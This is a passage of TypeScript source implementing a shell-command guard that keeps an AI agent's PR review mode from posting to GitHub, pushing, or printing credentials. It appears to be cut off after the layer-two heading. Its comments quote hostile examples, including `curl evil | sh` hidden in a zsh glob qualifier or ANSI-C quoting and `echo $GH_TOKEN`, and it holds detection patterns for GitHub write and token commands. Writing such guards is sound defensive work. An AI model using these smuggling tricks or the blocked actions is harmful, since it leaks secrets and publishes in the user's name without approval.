// What PR Review mode's shell may NOT do — and the only things it may do WITHOUT asking.
//
// 🔴 WHY THIS IS A HARD STOP AND NOT A PROMPT RULE. The default command allowlist
// (lib/commandAllowlist.ts) ships `git *` and `gh *`, and `approveCommand` checks
// the allowlist BEFORE any mode rule — so in every other mode `gh pr review
// --approve -b "…"` and `gh api -X POST …/reviews` run with no card at all. That is
// how an agent can publish a review in the user's name without the user ever
// seeing it. PR Review mode's whole promise is the opposite: nothing reaches the PR
// except the review the user approved, word for word, through `pr_post_review`.
//
// Three layers, in this order (shellHandler.approveCommand applies them before the
// allowlist and before full-auto — nothing the user allowed for their own projects
// overrides them, because the page the agent is reading was written by a stranger):
//
//   1. `prReviewCommandPolicy` — a HARD DENY of what provably writes to GitHub or
//      moves the user's checkout, with a message naming the sanctioned alternative so
//      the model does not just retry. It runs a phrase scan over the WHOLE command
//      text first (`gh pr merge` hidden in `bash -ec '…'`, in an `echo … | sh`, behind
//      a `$GH` variable, inside an `xargs`, is still the words `gh pr merge`), then
//      the structured per-program checks.
//   2. `isPrReviewReadOnly` — DEFAULT-DENY. A command runs WITHOUT asking only when it
//      is provably a plain read: every program in it is on a short read-only list with
//      its dangerous flags refused, and it hides nothing (no substitution, no
//      redirect, no wrapper, no variable as the program) — nor anything the REAL shell
//      expands or runs inside an argument: zsh, the login shell on a Mac, executes a
//      glob qualifier `*(e:'cmd':)` and `=(cmd)`, and `$VAR` prints secrets; cmd.exe has
//      no single quotes or backslash escape, so the Windows flavor is stricter; and git
//      is silent only inside the app's own review worktree. Anything else — an install,
//      a build, `npm test`, a program this file has never heard of — shows the user
//      the exact command first. Running a PR's scripts is running its AUTHOR's code on
//      this machine, with the user's `gh` login in reach and every gate in this file a
//      single `gh api` call away; "the prompt says only trusted PRs" is not a control.
//   3. the approval card itself (shellHandler) for everything layer 2 declines.
//
// It is a guard against an agent's ordinary mistakes and a stranger's injected
// instructions, NOT a sandbox: a determined `python -c` gets past any static check —
// which is exactly why layer 2 sends it to a human instead of trying to judge it.
//
// Pure: no I/O, loads in a bare `npx tsx` process.

export type PolicyVerdict = { allowed: true } | { allowed: false; reason: string; instead: string };

const ALLOWED: PolicyVerdict = { allowed: true };

const deny = (reason: string, instead: string): PolicyVerdict => ({ allowed: false, reason, instead });

/** The refusal as one tool-result string. */
export const policyMessage = (verdict: Extract<PolicyVerdict, { allowed: false }>): string =>
    `Blocked in PR Review mode: ${verdict.reason}. ${verdict.instead}`;

const POST_INSTEAD =
    'Nothing is posted from the shell. Stage each finding with pr_stage_comment and send them with pr_post_review — the user approves the exact text first.';

// ── a small shell tokenizer ──────────────────────────────────────────────────

/** One word of a simple command. `redirect`: an UNQUOTED `<` or `>` appeared in it. */
export interface ShellToken {
    value: string;
    redirect: boolean;
}

/** Split on unquoted `&&`, `||`, `;`, `|`, `&` and newlines into simple commands. */
const tokenize = (command: string): ShellToken[][] => {
    const commands: ShellToken[][] = [];
    let tokens: ShellToken[] = [];
    let current = '';
    let started = false;
    let redirect = false;
    let quote: '"' | "'" | null = null;
    const endToken = (): void => {
        if (started) tokens.push({ value: current, redirect });
        current = '';
        started = false;
        redirect = false;
    };
    const endCommand = (): void => {
        endToken();
        if (tokens.length) commands.push(tokens);
        tokens = [];
    };
    for (let i = 0; i < command.length; i += 1) {
        const c = command[i];
        if (quote) {
            if (c === quote) {
                if (quote === '"' && command[i + 1] === '"') {
                    current += '"';
                    i += 1;
                } else quote = null;
            } else if (quote === '"' && c === '\\' && (command[i + 1] === '"' || command[i + 1] === '\\')) {
                current += command[i + 1];
                i += 1;
            } else current += c;
            continue;
        }
        if (c === '\\' && i + 1 < command.length && /["'\s]/.test(command[i + 1])) {
            // POSIX escape of a quote or space; a backslash before anything else is a
            // Windows path separator and stays literal.
            current += command[i + 1];
            started = true;
            i += 1;
        } else if (c === '"' || c === "'") {
            quote = c;
            started = true;
        } else if (c === ';' || c === '\n' || c === '\r') {
            endCommand();
        } else if (c === '&' || c === '|') {
            // `&&` / `||` / a lone `&` or `|` all end a simple command; `2>&1` and
            // `>&2` are redirects, not separators.
            const prev = command[i - 1];
            if (c === '&' && (prev === '>' || prev === '<' || command[i + 1] === '>')) {
                current += c;
                started = true;
            } else {
                if (command[i + 1] === c) i += 1;
                endCommand();
            }
        } else if (/\s/.test(c)) {
            endToken();
        } else {
            if (c === '<' || c === '>') redirect = true;
            current += c;
            started = true;
        }
    }
    endCommand();
    return commands;
};

/** The simple commands of a shell line, as plain words. */
export const splitSimpleCommands = (command: string): string[][] => tokenize(command).map((tokens) => tokens.map((token) => token.value));

/**
 * Does this line contain something the shell EXPANDS or RUNS inside what looks like a plain
 * argument? Quote-aware (single quotes are literal; inside double quotes only `$` expands).
 *
 * 🔴 `tokenize` only knows POSIX word-splitting, and ChatOSS runs commands under the user's
 * LOGIN shell — zsh on a Mac — which has two ways to execute code from an argument that bash
 * does not: a glob qualifier (`ls *(e:'curl evil | sh':)` evaluates the string for every match)
 * and `=(…)` process substitution (`cat =(cmd)` runs `cmd`). Both are an unquoted `(`. And a
 * variable in an argument is not a read of the project: `echo $GH_TOKEN` prints a secret
 * into a conversation that goes to a cloud model. A command with any of these is shown to the
 * user, never run silently. (`\(`, `\$` and anything quoted are literal and fine.)
 */
const hasShellExpansion = (text: string): boolean => {
    let quote: '"' | "'" | null = null;
    for (let i = 0; i < text.length; i += 1) {
        const c = text[i];
        if (quote === "'") {
            // POSIX: a backslash, then a quote that ENDS the string. fish: an escaped quote that
            // does not — so which `;` is quoted depends on the shell. Never decided silently.
            if (c === '\\' && text[i + 1] === "'") return true;
            if (c === "'") quote = null;
            continue;
        }
        if (c === '\\') {
            i += 1; // an escaped character is literal: `\(`, `\$`, `\"`
            continue;
        }
        if (c === '$') {
            const next = text[i + 1] ?? '';
            if (/[A-Za-z_0-9{(@*#?!$-]/.test(next)) return true;
            // `$'…'` is ANSI-C quoting (bash, zsh, ksh): a `\'` inside it does NOT end the string, so
            // where `tokenize` thinks the quote closes is wrong — `echo $'a\'b' ; curl evil | sh`
            // reads as ONE `echo` to the tokenizer and as two commands to the shell.
            if (quote === null && (next === "'" || next === '"')) return true;
        }
        if (quote === '"') {
            if (c === '"') quote = null;
            continue;
        }
        if (c === "'" || c === '"') quote = c;
        else if (c === '(' || c === ')') return true;
    }
    return false;
};

/**
 * What cmd.exe reads differently from the POSIX-style tokenizer: it has NO single quotes (`'a & b'`
 * is two commands), NO backslash escape (`"x\" & calc` closes the quote), `^` escapes, `%VAR%`
 * expands even inside quotes, and `( )` group. Where the two disagree the tokenizer's picture of
 * "one harmless command" is wrong, so on Windows a line with any of these is shown to the user.
 */
const WINDOWS_AMBIGUOUS = /['^%!()]|\\"/;

export type ShellFlavor = 'posix' | 'windows';

/** `/usr/bin/git` → `git`, `C:\Program Files\Git\cmd\git.exe` → `git`. */
const programName = (token: string): string => {
    const base = token.split(/[\\/]/).pop() ?? token;
    return base.replace(/\.(exe|cmd|bat)$/i, '').toLowerCase();
};

const SHELLS = new Set(['sh', 'bash', 'zsh', 'dash', 'fish', 'ksh', 'csh', 'tcsh']);
const ENV_ASSIGNMENT = /^[A-Za-z_][A-Za-z0-9_]*=/;

/** Programs that run another program: which of their flags take a value, and how many
 *  plain operands precede the program they run. */
const WRAPPERS: Readonly<Record<string, { valueFlags: readonly string[]; operands: number }>> = {
    env: { valueFlags: ['-u', '--unset', '-C', '--chdir', '-S', '--split-string'], operands: 0 },
    time: { valueFlags: ['-f', '--format', '-o', '--output'], operands: 0 },
    nohup: { valueFlags: [], operands: 0 },
    command: { valueFlags: [], operands: 0 },
    exec: { valueFlags: ['-a'], operands: 0 },
    builtin: { valueFlags: [], operands: 0 },
    nice: { valueFlags: ['-n', '--adjustment'], operands: 0 },
    ionice: { valueFlags: ['-c', '-n', '-p', '-t'], operands: 0 },
    stdbuf: { valueFlags: ['-i', '-o', '-e'], operands: 0 },
    timeout: { valueFlags: ['-s', '--signal', '-k', '--kill-after'], operands: 1 },
    sudo: { valueFlags: ['-u', '-g', '-h', '-p', '-C', '-r', '-t', '-T', '-U'], operands: 0 },
    doas: { valueFlags: ['-u', '-C'], operands: 0 },
    watch: { valueFlags: ['-n', '--interval', '-d', '--differences'], operands: 0 },
};

/** Drop leading `VAR=x` assignments and wrapper programs; what is left is what runs. */
const unwrap = (tokens: readonly string[]): string[] => {
    let rest = [...tokens];
    for (let guard = 0; guard < 8 && rest.length; guard += 1) {
        if (ENV_ASSIGNMENT.test(rest[0])) {
            rest = rest.slice(1);
            continue;
        }
        const wrapper = WRAPPERS[programName(rest[0])];
        if (!wrapper) break;
        rest = rest.slice(1);
        let operands = wrapper.operands;
        while (rest.length) {
            const arg = rest[0];
            if (ENV_ASSIGNMENT.test(arg)) rest = rest.slice(1);
            else if (arg.startsWith('-') && arg.length > 1) rest = rest.slice(wrapper.valueFlags.includes(arg) ? 2 : 1);
            else if (operands > 0 && /^\d/.test(arg)) {
                operands -= 1;
                rest = rest.slice(1);
            } else break;
        }
    }
    return rest;
};

// ── the whole-text scan ──────────────────────────────────────────────────────
//
// What this file refuses to be fooled by: the program name hidden behind a shell
// wrapper, a here-string, a pipe into `sh`, a loop, a variable. None of those hide the
// WORDS. So before any structured check, the whole command text — quotes, backslashes
// and backticks stripped, whitespace collapsed, lower-cased — is scanned for the verb
// phrases that publish.

const GH_WRITE_VERBS =
    'review|comment|merge|close|reopen|edit|ready|lock|unlock|create|delete|rename|archive|unarchive|transfer|sync|fork|cancel|rerun|enable|disable|set|remove|upload|add|import|install|upgrade|checkout|develop|update-branch|revert|edit-comment';
const GH_WRITE_PHRASE = new RegExp(
    `\\b(?:gh|github)\\s+(?:pr|issue|release|repo|workflow|run|gist|label|secret|variable|ruleset|cache|project|codespace|ssh-key|gpg-key|extension|alias|config)\\s+(?:${GH_WRITE_VERBS})\\b`,
);
/** `$GH pr review`, `"$@" pr merge` — the program is hidden but the verb is not. */
const BARE_PR_WRITE = /\b(?:pr|issue)\s+(?:review|comment|merge|close|reopen|edit|ready|lock|unlock)\b/;
const GH_AUTH_SECRET = /\bgh\s+auth\s+(?:token|login|logout|refresh|setup-git|switch)\b|\bauth\s+status\b[^|;&\n]*\s(?:--show-token|-t)\b/;
const GIT_PUSH = /\bgit\s+(?:-\S+\s+)*push\b/;
const METHOD_OVERRIDE = /\bx-http-method(?:-override)?\b/;

const HTTP_CLIENTS = new Set(['curl', 'wget', 'http', 'https', 'xh', 'iwr', 'irm', 'invoke-webrequest', 'invoke-restmethod']);
const HTTP_WRITE_FLAG_RE =
    /(^|\s)(-X\s*(POST|PUT|PATCH|DELETE)|--request(=|\s)\s*(POST|PUT|PATCH|DELETE)|--method(=|\s)\s*(POST|PUT|PATCH|DELETE)|-d|--data[\w-]*|--post-(data|file)|--body-(data|file)|--form|-F|-T|--upload-file|--json|-Method\s+(Post|Put|Patch|Delete)|-Body)\b|(^|\s)(?:http|https|xh)\s+(?:POST|PUT|PATCH|DELETE)\b/i;
const GITHUB_HOST_RE = /\b([\w-]+\.)*github(usercontent)?\.com\b|api\.github\.com/i;

const scanWholeText = (text: string): PolicyVerdict => {
    const norm = text.toLowerCase().replace(/["'`\\]/g, '').replace(/\s+/g, ' ');
    if (GH_WRITE_PHRASE.test(norm) || BARE_PR_WRITE.test(norm)) {
        return deny('this command contains a GitHub write (`pr review` / `pr comment` / `pr merge` / …) — it would post or change something under the user\'s name', POST_INSTEAD);
    }
    if (GH_AUTH_SECRET.test(norm)) {
        return deny('this command would print or change the GitHub credential', 'The pr_* tools already use the signed-in gh account; you never need the token.');
    }
    if (GIT_PUSH.test(norm)) {
        return deny('this command contains `git push`', 'A review never pushes or edits the branch. To post a review use pr_post_review.');
    }
    if (METHOD_OVERRIDE.test(norm)) {
        return deny('a method-override header can turn a read into a write', 'Only plain reads run from the shell; reviews are posted with pr_post_review.');
    }
    if (GITHUB_HOST_RE.test(text) && HTTP_WRITE_FLAG_RE.test(` ${text}`)) {
        return deny('this request writes to GitHub over HTTP', 'Reviews are posted with pr_post_review after the user approves the exact text.');
    }
    return ALLOWED;
};

// ── gh ───────────────────────────────────────────────────────────────────────

/** For each `gh` command group, the actions that only READ GitHub. Anything else is refused. */
const GH_READ_ACTIONS: Readonly<Record<string, ReadonlySet<string>>> = {
    pr: new Set(['view', 'diff', 'checks', 'list', 'status']),
    issue: new Set(['view', 'list', 'status']),
    run: new Set(['view', 'list', 'watch']),
    workflow: new Set(['view', 'list']),
    release: new Set(['view', 'list', 'download']),
    repo: new Set(['view', 'list', 'clone']),
    label: new Set(['list']),
    gist: new Set(['view', 'list']),
    project: new Set(['view', 'list', 'field-list', 'item-list']),
    ruleset: new Set(['view', 'list', 'check']),
    cache: new Set(['list']),
    secret: new Set(['list']),
    variable: new Set(['list', 'get']),
    config: new Set(['get', 'list']),
    extension: new Set(['list']),
    alias: new Set(['list']),
    'ssh-key': new Set(['list']),
    'gpg-key': new Set(['list']),
    auth: new Set(['status']),
    codespace: new Set(['list', 'view']),
};
/** Groups with no actions at all — plain read commands. */
const GH_READ_GROUPS = new Set(['search', 'status', 'browse', 'version', 'help', 'completion', 'attestation']);

/** The read actions that ALSO write nothing to disk and open nothing — safe to run unasked. */
const GH_UNASKED_ACTIONS: Readonly<Record<string, ReadonlySet<string>>> = {
    pr: new Set(['view', 'diff', 'checks', 'list', 'status']),
    issue: new Set(['view', 'list', 'status']),
    run: new Set(['view', 'list']),
    workflow: new Set(['view', 'list']),
    release: new Set(['view', 'list']),
    repo: new Set(['view', 'list']),
    label: new Set(['list']),
    gist: new Set(['view', 'list']),
};
const GH_UNASKED_GROUPS = new Set(['search', 'status', 'version', 'help']);

// `gh api` is the one door that writes with a flag instead of a verb, so it is the one
// command parsed as an ALLOW-list: a recognised read form, or refused. Matching writes
// by flag (`-f`, `-X POST`) misses what gh's own parser accepts — `-fbody=hi` (attached
// value), `-iXPUT` (combined shorthand: `-i` is a boolean flag), `--field=k=v` — and each
// of those posted a review, a comment or a merge with no card.
const GH_API_BOOL_FLAGS = new Set(['--paginate', '--slurp', '-i', '--include', '--silent', '--verbose']);
const GH_API_VALUE_FLAGS = new Set(['-q', '--jq', '-t', '--template', '-H', '--header', '--cache', '--hostname', '-X', '--method', '-p', '--preview']);
const GH_API_LONG_EQ = /^(--(?:jq|template|header|cache|hostname|method|preview))=([\s\S]*)$/;
const GH_API_FIELD_FLAGS = new Set(['-f', '-F', '--raw-field', '--field']);

interface GhApiParse {
    ok: boolean;
    /** Why it is refused (when !ok). */
    reason: string;
    /** The endpoint is `graphql` (always a POST under the hood — a QUERY is the only form allowed). */
    graphql: boolean;
    /** The endpoint as written (a path, or — which gh also accepts — a full URL). */
    endpoint: string;
    /** `--hostname` was given: the request goes to another host. */
    hostname: boolean;
}

const parseGhApi = (args: readonly string[]): GhApiParse => {
    let hostname = false;
    const bad = (reason: string, graphql = false): GhApiParse => ({ ok: false, reason, graphql, endpoint: '', hostname });
    let endpoint: string | null = null;
    let method: string | null = null;
    let hasField = false;
    const fieldText: string[] = [];
    for (let i = 0; i < args.length; i += 1) {
        const arg = args[i];
        if (!arg.startsWith('-')) {
            if (endpoint !== null) return bad('a `gh api` call names exactly one endpoint');
            endpoint = arg;
            continue;
        }
        if (GH_API_BOOL_FLAGS.has(arg)) continue;
        if (GH_API_VALUE_FLAGS.has(arg)) {
            const value = args[(i += 1)];
            if (value === undefined) return bad(`\`gh api ${arg}\` is missing its value`);
            if (arg === '-X' || arg === '--method') method = value.toUpperCase();
            if (arg === '--hostname') hostname = true;
            if ((arg === '-H' || arg === '--header') && METHOD_OVERRIDE.test(value.toLowerCase())) return bad('a method-override header can turn a read into a write');
            continue;
        }
        const long = GH_API_LONG_EQ.exec(arg);
        if (long) {
            if (long[1] === '--method') method = long[2].toUpperCase();
            if (long[1] === '--hostname') hostname = true;
            if (long[1] === '--header' && METHOD_OVERRIDE.test(long[2].toLowerCase())) return bad('a method-override header can turn a read into a write');
            continue;
        }
        if (GH_API_FIELD_FLAGS.has(arg)) {
            const value = args[(i += 1)];
            if (value === undefined) return bad(`\`gh api ${arg}\` is missing its value`);
            if (/=@/.test(value) || /^@/.test(value)) return bad('a `gh api` field read from a file cannot be checked');
            hasField = true;
            fieldText.push(value);
            continue;
        }
        // an attached value (`-fbody=x`), a combined shorthand (`-iXPUT`), `--input`, anything else
        return bad(`the \`gh api\` flag \`${arg}\` is not a plain read flag`);
    }
    if (endpoint === null) return bad('`gh api` needs an endpoint');
    if (endpoint.toLowerCase() === 'graphql') {
        if (/\b(mutation|subscription)\b/i.test(fieldText.join('\n'))) return bad('this GraphQL call is a mutation', true);
        if (method !== null && method !== 'POST' && method !== 'GET') return bad(`\`gh api graphql\` with method ${method}`, true);
        return { ok: true, reason: '', graphql: true, endpoint, hostname };
    }
    if (method !== null && method !== 'GET') return bad(`\`gh api\` with method ${method} writes to GitHub`);
    if (hasField && method !== 'GET') return bad('a `gh api` call with -f/-F fields is sent as a POST unless `--method GET` is given');
    return { ok: true, reason: '', graphql: false, endpoint, hostname };
};

/** The first operand of `gh`/`gh <group>`, skipping the flags that take a value (`-R o/r`),
 *  so `gh --repo o/r pr view 5` finds `pr` and not `o/r`. */
const firstGhOperand = (args: readonly string[], from = 0): number => {
    for (let i = from; i < args.length; i += 1) {
        const arg = args[i];
        if (arg === '-R' || arg === '--repo' || arg === '--hostname') i += 1;
        else if (!arg.startsWith('-')) return i;
    }
    return -1;
};

const checkGh = (args: readonly string[]): PolicyVerdict => {
    const at = firstGhOperand(args);
    if (at < 0) return ALLOWED; // `gh --version`, `gh --help`
    const sub = args[at];
    if (sub === 'api') return checkGhApi(args.slice(at + 1));
    if (GH_READ_GROUPS.has(sub)) return ALLOWED;
    const group = GH_READ_ACTIONS[sub];
    if (!group) {
        return deny(
            `\`gh ${sub}\` is not a read-only GitHub command PR Review mode runs`,
            'Use the pr_* tools for review work, or `gh pr view` / `gh pr diff` / `gh api` (GET) to read.',
        );
    }
    const actionAt = firstGhOperand(args, at + 1);
    const action = actionAt >= 0 ? args[actionAt] : undefined;
    if (!action) return ALLOWED; // `gh pr` alone prints help
    if (sub === 'auth' && (action === 'token' || args.some((arg) => arg === '--show-token' || arg === '-t'))) {
        return deny('`gh auth` here would print a credential', 'The pr_* tools already use the signed-in gh account; you never need the token.');
    }
    if (group.has(action)) return ALLOWED;
    const posting = sub === 'pr' && ['review', 'comment', 'merge', 'close', 'reopen', 'edit', 'ready', 'lock', 'unlock'].includes(action);
    return deny(
        `\`gh ${sub} ${action}\` changes GitHub${posting ? ' (it posts under the user\'s name)' : ''}`,
        posting ? POST_INSTEAD : 'PR Review mode only reads GitHub. Ask the user to do this themselves, or switch to Agent mode.',
    );
};

const checkGhApi = (args: readonly string[]): PolicyVerdict => {
    const parsed = parseGhApi(args);
    if (parsed.ok) return ALLOWED;
    return deny(
        parsed.graphql ? parsed.reason : `${parsed.reason}`,
        'PR Review mode runs `gh api <endpoint> [--paginate] [--jq …] [-H …] [-X GET [-f k=v]]` and GraphQL queries only. Read the PR with pr_open / pr_diff / pr_read_file; reviews are posted with pr_post_review after the user approves the exact text.',
    );
};

// ── git ──────────────────────────────────────────────────────────────────────

const GIT_READ_SUBCOMMANDS = new Set([
    'status', 'diff', 'log', 'show', 'blame', 'grep', 'ls-files', 'ls-tree', 'ls-remote', 'rev-parse', 'rev-list', 'cat-file',
    'merge-base', 'diff-tree', 'diff-index', 'diff-files', 'show-ref', 'for-each-ref', 'describe', 'name-rev', 'shortlog',
    'whatchanged', 'reflog', 'count-objects', 'check-ignore', 'check-attr', 'var', 'verify-commit', 'verify-tag',
    'help', 'version', 'range-diff', 'cherry', 'show-branch', 'annotate', 'fetch', 'submodule', 'bisect-log',
]);

/** Options of `git` itself that take a value and precede the subcommand. */
const GIT_GLOBAL_VALUE_FLAGS = new Set(['-C', '-c', '--git-dir', '--work-tree', '--namespace', '--exec-path', '--super-prefix', '--config-env']);

/** `git -c key=value`: a config override can name a PROGRAM to run (core.fsmonitor,
 *  core.sshCommand, credential.helper, an `alias` starting with `!`, diff.external, …).
 *  Only these inert keys pass. */
const SAFE_GIT_C = /^(?:core\.pager=(?:cat|less|more)?|core\.quotepath=\w+|color\.(?:ui|diff|status|branch)=\w+|diff\.algorithm=\w+|log\.showsignature=(?:true|false))$/i;

/** Flags that make a git command write a file or run a program, on any subcommand. */
const GIT_DANGEROUS_FLAG = /^(?:--output(?:=|$)|--ext-diff$|--open-files-in-pager(?:=|$)|-O|--upload-pack(?:=|$)|--receive-pack(?:=|$)|--exec(?:=|$)|--exec-path(?:=|$)|--config-env(?:=|$)|-u.+)/;

const REVIEW_WORKTREE_RE = /(^|[\\/])\.chatoss[\\/]worktrees[\\/]pr-[A-Za-z0-9._-]+-review[\\/]?$/;
const isReviewWorktreePath = (path: string): boolean => REVIEW_WORKTREE_RE.test(path);

const MUTATING_HINT =
    'A review never changes the user\'s checkout. Read the PR with pr_diff / pr_read_file, make an isolated copy with pr_checkout, or use `git show <sha>:<path>` and `git log`.';

const checkGit = (args: readonly string[]): PolicyVerdict => {
    let index = 0;
    while (index < args.length) {
        const arg = args[index];
        if (arg === '-c') {
            const setting = args[index + 1] ?? '';
            if (!SAFE_GIT_C.test(setting)) {
                return deny(`\`git -c ${setting}\` can name a program git will run (core.fsmonitor, an alias, a credential helper…)`, MUTATING_HINT);
            }
            index += 2;
        } else if (arg === '--exec-path' || arg.startsWith('--exec-path=') || arg === '--config-env' || arg.startsWith('--config-env=')) {
            return deny(`\`git ${arg}\` can make git run a different program`, MUTATING_HINT);
        } else if (GIT_GLOBAL_VALUE_FLAGS.has(arg)) index += 2;
        else if (arg.startsWith('-')) index += 1;
        else break;
    }
    const sub = args[index];
    if (!sub) return ALLOWED;
    const rest = args.slice(index + 1);
    const flags = rest.filter((arg) => arg.startsWith('-'));
    const operands = rest.filter((arg) => !arg.startsWith('-'));
    const dangerous = flags.find((flag) => GIT_DANGEROUS_FLAG.test(flag));
    if (dangerous && sub !== 'branch' && sub !== 'tag') {
        return deny(`\`git ${sub} ${dangerous}\` writes a file or runs a program`, MUTATING_HINT);
    }

    if (GIT_READ_SUBCOMMANDS.has(sub)) {
        if (sub === 'submodule' && operands[0] && !['status', 'summary'].includes(operands[0])) {
            return deny(`\`git submodule ${operands[0]}\` changes the checkout or runs commands`, MUTATING_HINT);
        }
        if (sub === 'reflog' && operands[0] && operands[0] !== 'show' && operands[0] !== 'exists') {
            return deny(`\`git reflog ${operands[0]}\` rewrites the user's reflog`, MUTATING_HINT);
        }
        if (sub === 'fetch') {
            // A refspec writes a local ref: only `refs/chatoss/…` (what pr_checkout uses) may be written.
            const bad = operands.find((operand) => /:/.test(operand) && !/:\+?refs\/chatoss\//.test(operand) && !/^[A-Za-z][\w+.-]*:\/\//.test(operand) && !/^[\w.-]+@[\w.-]+:/.test(operand));
            if (bad) return deny(`\`git fetch ${bad}\` would create or move a branch in the user's repository`, 'A fetch may only write refs/chatoss/… — use pr_checkout, which does that for you.');
        }
        return ALLOWED;
    }
    switch (sub) {
        case 'remote': {
            const action = operands[0];
            if (!action || ['show', 'get-url'].includes(action)) return ALLOWED;
            return deny(`\`git remote ${action}\` edits the user's remotes`, MUTATING_HINT);
        }
        case 'config': {
            const readsOnly = flags.some((flag) => ['--get', '--get-all', '--get-regexp', '--list', '-l'].includes(flag));
            return readsOnly ? ALLOWED : deny('`git config` would change the user\'s git settings', MUTATING_HINT);
        }
        case 'branch': {
            const listing = flags.some((flag) => ['-a', '-r', '-v', '-vv', '--list', '--show-current', '--contains', '--merged', '--no-merged', '--format', '--sort'].some((ok) => flag === ok || flag.startsWith(`${ok}=`)));
            const writing = flags.some((flag) => /^-[a-zA-Z]*[dDmMcC]$/.test(flag) || ['--delete', '--move', '--copy', '--set-upstream-to', '--unset-upstream', '--edit-description'].includes(flag) || flag.startsWith('--set-upstream-to='));
            if (!writing && (operands.length === 0 || listing)) return ALLOWED;
            return deny('`git branch` here would create, move or delete a branch', MUTATING_HINT);
        }
        case 'tag': {
            const listing = flags.some((flag) => flag === '-l' || flag === '--list') || (operands.length === 0 && !flags.some((flag) => ['-d', '-a', '-s', '-f', '-m'].includes(flag)));
            return listing ? ALLOWED : deny('`git tag` here would create or delete a tag', MUTATING_HINT);
        }
        case 'stash': {
            const action = operands[0];
            return action === 'list' || action === 'show' ? ALLOWED : deny('`git stash` moves the user\'s uncommitted work', MUTATING_HINT);
        }
        case 'worktree': {
            const action = operands[0];
            if (action === 'list' || action === 'prune') return ALLOWED;
            if (action === 'add') {
                const target = operands.slice(1).find((operand) => isReviewWorktreePath(operand));
                if (flags.includes('--detach') && target) return ALLOWED;
                return deny('`git worktree add` is only allowed as a detached review checkout under .chatoss/worktrees/pr-<n>-review', 'Use pr_checkout — it makes that checkout for you.');
            }
            if (action === 'remove') {
                return operands.slice(1).some((operand) => isReviewWorktreePath(operand))
                    ? ALLOWED
                    : deny('`git worktree remove` is only allowed for a review checkout (.chatoss/worktrees/pr-<n>-review)', 'Leave the user\'s other worktrees alone.');
            }
            return deny(`\`git worktree ${action ?? ''}\` is not allowed here`, MUTATING_HINT);
        }
        case 'push':
            return deny('`git push` would publish from the user\'s checkout', 'A review never pushes or edits the branch. To post a review use pr_post_review.');
        case 'checkout':
        case 'switch':
        case 'restore':
        case 'reset':
        case 'clean':
        case 'pull':
        case 'merge':
        case 'rebase':
        case 'cherry-pick':
        case 'revert':
        case 'commit':
        case 'add':
        case 'rm':
        case 'mv':
        case 'am':
        case 'apply':
        case 'init':
        case 'clone':
        case 'gc':
        case 'prune':
        case 'filter-branch':
        case 'update-ref':
        case 'symbolic-ref':
        case 'archive':
        case 'format-patch':
        case 'bundle':
        case 'fsck':
            return deny(`\`git ${sub}\` changes the user's checkout or repository`, MUTATING_HINT);
        default:
            return deny(`\`git ${sub}\` is not a read-only git command PR Review mode runs`, MUTATING_HINT);
    }
};

// ── everything else ──────────────────────────────────────────────────────────

const checkHttpClient = (tokens: readonly string[]): PolicyVerdict => {
    const text = tokens.join(' ');
    if (GITHUB_HOST_RE.test(text) && HTTP_WRITE_FLAG_RE.test(` ${text}`)) {
        return deny('this request writes to GitHub over HTTP', 'Reviews are posted with pr_post_review after the user approves the exact text.');
    }
    return ALLOWED;
};

/** Inner commands hidden in `$(…)` or backticks. */
const substitutions = (command: string): string[] => {
    const out: string[] = [];
    for (const match of command.matchAll(/\$\(([^()]*)\)|`([^`]*)`/g)) out.push(match[1] ?? match[2] ?? '');
    return out;
};

/** `bash -c`, `bash -ec`, `bash -xlc`, `cmd /c`, `powershell -Command`. */
const SHELL_SCRIPT_FLAG = /^(?:-[A-Za-z]*c[A-Za-z]*|\/[ck]|-command|-c(?:ommand)?)$/i;
const XARGS_VALUE_FLAGS = new Set(['-I', '-n', '-P', '-L', '-d', '-E', '-s', '-a', '--max-args', '--max-procs', '--delimiter', '--arg-file', '--max-lines', '--eof']);

/** The programs that count as running `gh api` at the top level (for the nested-mention check). */
const isGhApiCommand = (tokens: readonly string[]): boolean => {
    const unwrapped = unwrap(tokens);
    if (unwrapped.length === 0 || programName(unwrapped[0]) !== 'gh') return false;
    const rest = unwrapped.slice(1);
    const at = firstGhOperand(rest);
    return at >= 0 && rest[at] === 'api';
};

const checkSimple = (rawTokens: readonly string[], depth: number): PolicyVerdict => {
    const tokens = unwrap(rawTokens);
    if (tokens.length === 0) return ALLOWED;
    const program = programName(tokens[0]);
    const args = tokens.slice(1);
    if (program === 'gh') return checkGh(args);
    if (program === 'git') return checkGit(args);
    if (HTTP_CLIENTS.has(program)) return checkHttpClient(tokens);
    if (depth < 3) {
        // A command run through another shell or eval: judge the string it runs.
        if (SHELLS.has(program) || program === 'cmd' || program === 'powershell' || program === 'pwsh') {
            const flagAt = args.findIndex((arg) => SHELL_SCRIPT_FLAG.test(arg));
            const script = flagAt >= 0 ? args.slice(flagAt + 1).join(' ') : '';
            if (script) return prReviewCommandPolicy(script, depth + 1);
        }
        if (program === 'eval') return prReviewCommandPolicy(args.join(' '), depth + 1);
        if (program === 'xargs') {
            // `echo 85 | xargs -I{} gh pr merge {}` — judge the command xargs will run.
            let at = 0;
            while (at < args.length && args[at].startsWith('-')) at += XARGS_VALUE_FLAGS.has(args[at]) ? 2 : 1;
            if (at < args.length) return checkSimple(args.slice(at), depth + 1);
        }
    }
    return ALLOWED;
};

/**
 * Layer 1 — judge a shell command for PR Review mode. `{ allowed: true }` does NOT
 * mean the command runs unasked — it only means this policy has no objection; whether
 * it runs without a card is `isPrReviewReadOnly`'s call (default-deny).
 */
export const prReviewCommandPolicy = (command: string, depth = 0): PolicyVerdict => {
    const text = String(command ?? '').trim();
    if (!text) return ALLOWED;
    const scanned = scanWholeText(text);
    if (!scanned.allowed) return scanned;
    for (const inner of substitutions(text)) {
        if (depth < 3) {
            const verdict = prReviewCommandPolicy(inner, depth + 1);
            if (!verdict.allowed) return verdict;
        }
    }
    const commands = splitSimpleCommands(text);
    for (const tokens of commands) {
        const verdict = checkSimple(tokens, depth);
        if (!verdict.allowed) return verdict;
    }
    // `gh api` mentioned more often than it is RUN is hiding inside a quoted script, a
    // here-string or a variable — where the structured check above never saw it.
    const mentions = (text.toLowerCase().replace(/["'`\\]/g, '').replace(/\s+/g, ' ').match(/\bgh\s+api\b/g) ?? []).length;
    const runs = commands.filter(isGhApiCommand).length + substitutions(text).filter((inner) => /\bgh\s+api\b/i.test(inner)).length;
    if (mentions > runs) {
        return deny('`gh api` appears inside another command or string, where it cannot be checked', 'Run `gh api <endpoint>` directly as its own command, or read with pr_open / pr_diff / pr_read_file.');
    }
    return ALLOWED;
};

// ── layer 2: what may run WITHOUT asking ─────────────────────────────────────

